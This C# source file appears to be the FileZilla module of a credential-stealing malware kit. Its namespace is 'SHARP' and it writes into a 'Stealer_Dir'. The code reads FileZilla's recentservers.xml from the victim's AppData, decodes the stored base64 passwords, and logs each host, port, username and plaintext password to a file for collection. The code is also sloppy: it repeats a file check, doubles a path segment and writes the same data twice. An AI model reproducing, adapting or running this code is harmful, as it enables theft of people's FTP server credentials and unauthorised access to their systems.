using System;
using System.IO;
using System.Text;
using System.Xml;
using System.Threading.Tasks;


namespace SHARP
{
    class FileZilla
    {
        private static StringBuilder SB = new StringBuilder();
        public static readonly string FzPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), @"FileZilla\recentservers.xml");

        public static async Task GetFileZilla(string head)
        {
            string Stealer_Dir = head;
            if (!File.Exists(FzPath))
                return;

            Directory.CreateDirectory(Stealer_Dir + "\\FTP\\FileZilla");
            GetDataFileZilla(FzPath, Stealer_Dir + "\\FTP\\FileZilla" + "\\FTP\\FileZilla.log");


        }
        public static void GetDataFileZilla(string PathFZ, string SaveFile, string RS = "RecentServers", string Serv = "Server")
        {
            try
            {
                if (File.Exists(PathFZ))
                {
                    if (File.Exists(PathFZ))
                    {
                        var xf = new XmlDocument();
                        xf.Load(PathFZ);
                        foreach (XmlElement XE in ((XmlElement)xf.GetElementsByTagName(RS)[0]).GetElementsByTagName(Serv))
                        {
                            var Host = XE.GetElementsByTagName("Host")[0].InnerText;
                            var Port = XE.GetElementsByTagName("Port")[0].InnerText;
                            var User = XE.GetElementsByTagName("User")[0].InnerText;
                            var Pass = (Encoding.UTF8.GetString(Convert.FromBase64String(XE.GetElementsByTagName("Pass")[0].InnerText)));
                            if (!string.IsNullOrEmpty(Host) && !string.IsNullOrEmpty(Port) && !string.IsNullOrEmpty(User) && !string.IsNullOrEmpty(Pass))
                            {
                                SB.AppendLine($"Host: {Host}");
                                SB.AppendLine($"Port: {Port}");
                                SB.AppendLine($"User: {User}");
                                SB.AppendLine($"Pass: {Pass}\r\n");
                                Counting.FileZilla++;
                            }
                            else
                            {
                                break;
                            }
                        }
                        if (SB.Length > 0)
                        {
                            File.AppendAllText(SaveFile, SB.ToString());
                        }
                    }

                    if (SB.Length > 0)
                    {
                        File.AppendAllText(SaveFile, SB.ToString());
                    }
                }

            }
            catch (Exception e)
            {
                Console.WriteLine(e);
            }
        }
       
    }
}
